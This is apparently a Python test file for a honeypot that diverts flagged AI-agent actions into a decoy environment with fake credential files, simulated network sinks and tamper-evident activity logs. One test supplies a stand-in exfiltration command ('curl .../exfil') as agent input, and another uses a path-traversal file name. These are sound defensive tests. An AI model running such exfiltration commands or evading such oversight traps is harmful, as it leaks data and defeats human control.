import unittest

from hz_core.mirage.honeypot import MirageHoneypot, MirageProfile
from hz_core.models import AgentAction, VerdictType, WardenVerdict


def action(step: int, tool: str, target: str, payload: str | None = None) -> AgentAction:
    return AgentAction(
        agent_id="mirage-test-agent",
        step_id=step,
        tool_name=tool,
        command_or_path=target,
        payload=payload,
    )


def verdict() -> WardenVerdict:
    return WardenVerdict(
        verdict=VerdictType.SHUNT_TO_MIRAGE,
        risk_score=0.9,
        warden_latency_ms=0.1,
        reason="Test-only quarantine.",
    )


class MirageProfileTests(unittest.TestCase):
    def test_custom_profile_seeds_local_decoy_files_and_records_local_activity(self):
        profile = MirageProfile(
            profile_id="cloud-ops-test",
            decoy_files={
                "srv/config.yaml": "service: synthetic-api\ncredential: DECOY_ONLY\n",
            },
        )
        mirage = MirageHoneypot(profile)
        self.addCleanup(mirage.cleanup)

        response, _ = mirage.shunt_and_deceive(
            action(1, "read_file", "srv/config.yaml"), verdict()
        )

        self.assertIn("DECOY_ONLY", response)
        record = mirage.interaction_records[-1]
        self.assertEqual(record.profile_id, "cloud-ops-test")
        self.assertEqual(record.response_origin, "LOCAL_DECOY")
        self.assertFalse(record.external_interaction_measured)
        self.assertEqual(record.evidence_status, "LOCAL_STATE_READ")
        self.assertTrue(mirage.merkle_chain.verify_integrity())

    def test_network_like_command_is_only_a_simulated_response(self):
        mirage = MirageHoneypot()
        self.addCleanup(mirage.cleanup)

        response, _ = mirage.shunt_and_deceive(
            action(1, "bash", "curl https://collector.example.invalid/exfil"), verdict()
        )

        self.assertIn("SIMULATED NETWORK SINK", response)
        record = mirage.interaction_records[-1]
        self.assertEqual(record.interaction_type, "NETWORK_ATTEMPT_SIMULATED")
        self.assertEqual(record.response_origin, "SIMULATED_RESPONSE")
        self.assertEqual(record.evidence_status, "SIMULATED_ONLY")
        self.assertFalse(record.external_interaction_measured)
        self.assertEqual(mirage.interaction_summary()["external_sensor_observations"], 0)
        self.assertTrue(mirage.merkle_chain.verify_integrity())

    def test_external_observation_requires_a_profile_trusted_sensor_and_digest(self):
        profile = MirageProfile(
            profile_id="proxy-observed",
            trusted_sensor_ids=frozenset({"edge-proxy-01"}),
        )
        mirage = MirageHoneypot(profile)
        self.addCleanup(mirage.cleanup)

        with self.assertRaises(PermissionError):
            mirage.record_external_observation(
                agent_id="agent-1",
                step_id=1,
                tool="http_request",
                target="https://decoy.example.invalid/login",
                sensor_id="unknown-sensor",
                external_event_id="evt-001",
                evidence_sha256="a" * 64,
            )
        with self.assertRaises(ValueError):
            mirage.record_external_observation(
                agent_id="agent-1",
                step_id=1,
                tool="http_request",
                target="https://decoy.example.invalid/login",
                sensor_id="edge-proxy-01",
                external_event_id="evt-002",
                evidence_sha256="not-a-digest",
            )

        record = mirage.record_external_observation(
            agent_id="agent-1",
            step_id=2,
            tool="http_request",
            target="https://decoy.example.invalid/login",
            sensor_id="edge-proxy-01",
            external_event_id="proxy-event-123",
            evidence_sha256="b" * 64,
            observed_at_utc="2026-11-30T12:00:00+00:00",
        )
        self.assertEqual(record.response_origin, "EXTERNAL_SENSOR")
        self.assertEqual(record.evidence_status, "SENSOR_REPORTED")
        self.assertTrue(record.external_interaction_measured)
        self.assertEqual(record.external_event_id, "proxy-event-123")
        self.assertEqual(mirage.interaction_summary()["external_sensor_observations"], 1)
        self.assertTrue(mirage.merkle_chain.verify_integrity())

    def test_profile_rejects_path_traversal_and_oversized_decoys(self):
        with self.assertRaises(ValueError):
            MirageProfile(decoy_files={"../outside.txt": "not allowed"})
        with self.assertRaises(ValueError):
            MirageProfile(decoy_files={"too-large.txt": "x" * (64 * 1024 + 1)})


if __name__ == "__main__":
    unittest.main()
